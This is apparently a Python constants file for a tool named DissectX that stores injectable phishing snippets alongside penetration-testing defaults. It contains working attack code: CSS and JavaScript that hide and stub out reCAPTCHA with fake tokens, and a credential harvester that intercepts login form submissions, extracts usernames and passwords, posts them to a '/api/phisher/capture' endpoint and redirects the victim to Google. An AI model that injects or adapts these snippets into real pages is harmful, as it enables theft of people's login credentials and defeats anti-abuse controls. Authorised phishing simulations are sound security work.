"""
Project CONSTANTS: Centralized storage for DissectX string templates, patterns, and configurations.
"""

# --- Phishing Instrumentation Snippets ---

TRACKERS_REGEX = r'(recaptcha|analytics|googletagmanager|ruxitagentjs|monstat|metrix|fp|clear\.png|beacon|telemetry)'

CSS_INJECTION = """
<style>
    .g-recaptcha, #recaptcha-container, [src*="recaptcha"], .captcha-v2, .captcha-v3, #rc-anchor-container, .rc-anchor { display: none !important; visibility: hidden !important; pointer-events: none !important; opacity: 0 !important; }
    iframe[src*="recaptcha"], iframe[title*="recaptcha"], .rc-anchor-aria-status { display: none !important; }
</style>
"""

ERROR_SUPPRESSOR = """
<script>
window.onerror = function(msg, url, line) { return true; };
console.error = function() {};
window.grecaptcha = {
    enterprise: { execute: () => Promise.resolve('DISSECTX_STUBBED_TOKEN'), reset: () => {}, ready: (cb) => { if(cb) cb(); }, render: () => 'stub' },
    execute: () => Promise.resolve('DISSECTX_STUBBED_TOKEN'), ready: (cb) => { if(cb) cb(); }, render: () => 'stub', getResponse: () => 'DISSECTX_STUBBED_TOKEN'
};
</script>
"""

HARVESTER_JS = """
<script>
document.addEventListener('DOMContentLoaded', () => {
    setInterval(() => {
        ['.g-recaptcha', '#recaptcha-container', '.captcha-v2', '.captcha-v3', '[id*="offline"]'].forEach(s => {
            document.querySelectorAll(s).forEach(el => el.remove());
        });
    }, 500);

    const forms = document.querySelectorAll('form');
    forms.forEach(form => {
        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            const formData = new FormData(form);
            const data = {};
            formData.forEach((value, key) => { data[key.toLowerCase()] = value; });
            const username = data.username || data.user || data.email || data.login || data.userid || "";
            const password = data.password || data.pass || data.pwd || "";
            if (username || password) {
                await fetch('/api/phisher/capture', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ username, password, source: 'DISSECTX_INSTRUMENTED' })
                });
            }
            window.location.href = "https://www.google.com";
        });
    });
});
</script>
"""

# --- Penetration Testing Defaults ---

TOOL_PATHS = [
    "/opt/homebrew/bin/",
    "/usr/local/bin/",
    "/usr/bin/",
    "~/go/bin/"
]

WORDLIST_PATHS = [
    "/usr/share/wordlists/dirb/common.txt",
    "/usr/share/wordlists/common.txt",
    "/opt/homebrew/share/wordlists/common.txt"
]

FINDINGS_KEYWORDS = [
    "vuln", "critical", "high", "exploit", "warning", 
    "found", "injectable", "vulnerable", "exposed", "leak"
]

# --- UI Log Levels ---

LOG_LEVEL_INFO = "INFO"
LOG_LEVEL_SUCCESS = "SUCCESS"
LOG_LEVEL_WARNING = "WARNING"
LOG_LEVEL_ERROR = "ERROR"
